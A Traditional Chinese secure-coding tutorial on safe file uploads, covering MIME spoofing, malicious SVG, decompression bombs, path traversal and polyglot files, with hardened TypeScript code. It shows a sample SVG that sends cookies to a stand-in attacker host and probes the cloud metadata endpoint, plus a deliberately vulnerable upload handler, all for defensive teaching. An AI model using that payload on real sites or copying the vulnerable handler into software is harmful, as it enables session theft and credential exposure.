---
title: "處理不可信檔案上傳：MIME 偽造、多義檔與 SVG 陷阱"
---

**你會學到：** 為什麼接受使用者檔案比驗證 JSON 危險得多、如何防範 MIME 偽造、惡意 SVG、解壓縮炸彈與 polyglot 多義檔、如何用 magic bytes 檢查與內容定址儲存打造安全上傳流程，以及為什麼用 cookieless domain 提供檔案與上傳驗證同等重要。

檔案上傳跨越了 SaaS 系統裡風險最高的信任邊界之一。無論使用者上傳的是工作區 Logo、專案頭像或 PDF 發票附件，他們交給你的都是不可信的原始二進位資料——接下來會依序交給兩個複雜的解析器處理：你後端的影像處理函式庫，以及另一位使用者的瀏覽器。

## 必須預先防範的五種上傳攻擊

依據 OWASP File Upload Cheat Sheet，你的上傳管線至少要擋住五類具體攻擊：

| 攻擊類型 | 攻擊手法 | 核心防線 |
| --- | --- | --- |
| **MIME 與副檔名偽造** | 攻擊者把 `evil.html` 改名成 `logo.png`，並送出 `Content-Type: image/png` | 忽略檔名與 header，直接檢查檔案的 **magic bytes**（二進位簽章） |
| **惡意 SVG（XSS 與 SSRF）** | **SVG（Scalable Vector Graphics）** 本質是 XML，能藏 `<script>`、`onload="..."` 或外部 `<image href="http://169.254.169.254/...">` | 非必要直接拒收 SVG；若必須支援，用嚴格白名單淨化且絕不在主網域 inline 渲染 |
| **解壓縮炸彈（OOM）** | 只有 50 KB 的壓縮 PNG 宣告尺寸為 50,000 × 50,000 px，解碼後吃掉 ~10 GB 記憶體，直接讓 worker **OOM（Out of Memory）** 崩潰 | 在反向代理限制上傳大小，並在完整解碼**前**強制檢查像素上限 |
| **路徑穿越（Path traversal）** | 檔名設成 `../../etc/passwd`，誘騙直接用原檔名寫檔的程式覆蓋系統檔 | 絕不拿使用者檔名當儲存 key，一律用 **SHA-256** 內容雜湊或 UUID 命名 |
| **Polyglot 多義檔與 MIME 嗅探** | 同一個檔案同時是合法 GIF 與合法 HTML（`GIF89a<html><script>...`），在主網域被瀏覽器嗅探就會執行 | 重新編碼點陣圖、改用 cookieless domain 提供服務，並加上 `X-Content-Type-Options: nosniff` |

### 為什麼 SVG 是特別危險的陷阱

不同於 PNG 或 JPEG，SVG 是 **XML（Extensible Markup Language）** 文件，支援執行 JavaScript 與載入外部網路資源：

```xml
<!-- 惡意 SVG：在瀏覽器觸發 Stored XSS，在後端轉檔器觸發 SSRF -->
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://evil.example/steal?c='+document.cookie)">
  <image href="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="100" height="100" />
</svg>
```

如果你從 `https://app.example.com/uploads/logo.svg` 以 `Content-Type: image/svg+xml` 直接回傳這個檔案，只要有人點開網址就會在你主網域執行 **XSS（Cross-Site Scripting，跨站腳本攻擊）**（見[從第一性原理看 XSS](/blog/xss-from-first-principles)）。更糟的是，若後端 worker 用未強化的轉檔工具把這張 SVG 轉成 PNG，裡面的 `<image href="...">` 還可能對雲端 metadata 端點發動 **SSRF（Server-Side Request Forgery）**（見[防範 SSRF](/blog/preventing-ssrf)）。

## 打造安全的上傳管線（壞寫法 vs 正確寫法）

絕不要相信 `file.mimetype`（來自用戶端送的 `Content-Type`）或 `file.originalname`，兩者全都能由攻擊者任意偽造：

```ts
// 壞例子：輕信瀏覽器送的 MIME、拿原始檔名寫檔、解碼時不限像素
app.post('/api/projects/:id/avatar', upload.single('file'), async (req, res) => {
  if (req.file.mimetype !== 'image/png') return res.status(400).end();
  // 若 originalname 是 "../../.env" 就會發生路徑穿越
  await fs.writeFile(`./uploads/${req.file.originalname}`, req.file.buffer);
  // 解壓縮炸彈：50 KB 的惡意 PNG 在這裡就能配置數 GB 記憶體
  const thumb = await sharp(req.file.buffer).resize(256, 256).toBuffer();
  res.json({ ok: true, size: thumb.length });
});
```

正確做法是把關四個層級：反向代理大小上限、magic bytes 驗證、有限像素的重編碼，以及以內容雜湊為 key 的一次寫入物件儲存（**Amazon S3**、**Cloudflare R2** 或 **Google Cloud Storage（GCS）**）：

```ts
import crypto from 'node:crypto';
import { fileTypeFromBuffer } from 'file-type';
import sharp from 'sharp';

const ALLOWED_MIMES = new Set(['image/png', 'image/jpeg', 'image/webp']);
const MAX_UPLOAD_BYTES = 5 * 1024 * 1024;   // 壓縮後上限 5 MB
const MAX_INPUT_PIXELS = 25_000_000;        // 像素上限 5000 x 5000 px

export async function processAvatarUpload(rawBuffer: Buffer) {
  if (rawBuffer.byteLength === 0 || rawBuffer.byteLength > MAX_UPLOAD_BYTES) {
    throw new Error('File size out of bounds');
  }

  // 1. 檢查 magic bytes（如 PNG 為 89 50 4E 47 0D 0A 1A 0A），不看檔名或 header
  const detected = await fileTypeFromBuffer(rawBuffer);
  if (!detected || !ALLOWED_MIMES.has(detected.mime)) {
    throw new Error('Unsupported or spoofed file type');
  }

  // 2. 解碼前先卡像素上限，再重新編碼以清除 EXIF 與 polyglot 夾帶資料
  const cleanPng = await sharp(rawBuffer, { limitInputPixels: MAX_INPUT_PIXELS })
    .rotate() // 清除中繼資料前先校正方向
    .resize(1024, 1024, { fit: 'inside', withoutEnlargement: true })
    .png({ compressionLevel: 9 })
    .toBuffer();

  // 3. 以 SHA-256（Secure Hash Algorithm 256-bit）內容雜湊作為儲存 key
  const sha256 = crypto.createHash('sha256').update(cleanPng).digest('hex');
  const storageKey = `avatars/${sha256}.png`;

  // 寫入 S3/R2/GCS，使用不可變 key（絕不用使用者檔名）
  await objectStore.putObject({
    key: storageKey,
    body: cleanPng,
    contentType: 'image/png',
    ifNoneMatch: '*', // write-once 語意：相同雜湊絕不覆寫
  });

  return { storageKey, sha256, bytes: cleanPng.byteLength };
}
```

用 `sharp`（搭配 `limitInputPixels`）把點陣圖重新編碼一次，能同時達成三個安全目標：在吃光記憶體前擋下解壓縮炸彈、抹除可能洩漏隱私的 GPS／相機 EXIF 中繼資料，以及徹底銷毀夾帶在 polyglot 檔案尾端的惡意 HTML 或腳本。

## 安全地提供上傳檔案：Cookieless domain 與安全 Header

上傳驗證只做了一半，安全地把檔案送給瀏覽器是另一半。如果你直接從 `https://app.example.com/files/...` 提供使用者上傳的檔案，任何瀏覽器解析漏洞或漏網的 SVG／HTML 都會與你的應用程式處於**同一個 origin**，進而存取已登入 API（見 [Cookie、Token 與 BFF](/blog/cookies-tokens-and-bff)）。

用三道控制鎖死讀取層：

1. **改用獨立的 cookieless domain 託管檔案：** 把使用者檔案放在完全不同的主網域——例如 `https://usercontent.example-cdn.net`，而不要只放 `uploads.example.com`（因為設在 `Domain=.example.com` 的 cookie 還是會跟著送出去）。
2. **每個物件都強制加上嚴格的回應 header：**
   ```http
   Content-Type: image/png
   X-Content-Type-Options: nosniff
   Content-Disposition: attachment; filename="invoice-2026-04.pdf"
   Content-Security-Policy: default-src 'none'; sandbox
   ```
   - `X-Content-Type-Options: nosniff` 禁止瀏覽器把圖片或二進位檔擅自猜成 HTML／JS。
   - `Content-Disposition: attachment` 強制下載型檔案（如 PDF、CSV）存檔而非直接渲染。
   - `Content-Security-Policy: default-src 'none'; sandbox` 把線上預覽關進不透明的沙盒 origin，就算有 HTML 或 SVG 漏網也無法執行腳本。
3. **讀取驗證或背景完整性巡檢：** 把 SHA-256 雜湊一併存進 PostgreSQL，讀取時（或高流量情境用背景排程）重新驗證，一旦發現儲存層損毀或遭竄改就明確回報 `500`，絕不靜默送出被改過的位元組。

## 維運權衡

- **經由 API 緩衝上傳 vs Presigned URL 直傳 S3/R2/GCS：** 5 MB 以下的頭像直接走 API 同步驗證最簡單；但 50 MB 以上的影片或壓縮檔會塞爆 API 記憶體與 worker。大型檔案應改發短效 **presigned URL**（限制 `content-length-range`）讓用戶端直傳私有**隔離區（quarantine bucket）**，由隔離 worker 非同步完成 magic bytes 驗證、重編碼與選擇性的防毒掃描（如 ClamAV），確認安全後再搬到公開服務 bucket。
- **支援 SVG vs 只收點陣圖：** 若產品沒有向量 Logo 需求，直接拒收 SVG、只開放 PNG／JPEG／WebP 最省事。若必須支援 SVG，務必以嚴格 XML 白名單淨化（移除 `<script>`、`<foreignObject>`、所有 `on*` 事件屬性與外部 `href`），並固定從 cookieless domain 搭配 `sandbox` **CSP（Content Security Policy）** 提供。

## CI 自動化驗證

在 CI 加入對真實上傳端點的自動化安全測試，直接送入惡意測試檔：

- 把 HTML 檔案改名為 `avatar.png` 並偽造 `Content-Type: image/png` 上傳，斷言回傳 `400` 或 `415`。
- 上傳含 `<script>` 與 `onload=` 的 SVG，斷言被拒絕或遭完全清除。
- 上傳一個檔頭宣告 `50000 × 50000` 像素的小型 PNG，斷言 worker 乾淨拒絕且不爆記憶體。
- 上傳檔名為 `../../evil.png` 的檔案，斷言儲存 key 為不含路徑分隔符的 SHA-256 雜湊。
- 讀取已存檔案，斷言 HTTP 回應包含 `X-Content-Type-Options: nosniff` 及預期的 `Content-Disposition` 與 `Content-Security-Policy` header。

> [!PRINCIPLE] 核心原則
> 把每一個上傳檔案都當成懷有敵意的原始位元組。看 magic bytes 而不看檔名或 header、解碼前先卡死檔案大小與像素上限、把點陣圖重編碼後存入內容定址的一次寫入儲存，並從 cookieless domain 搭配 `nosniff` 與 sandboxed CSP 提供服務。
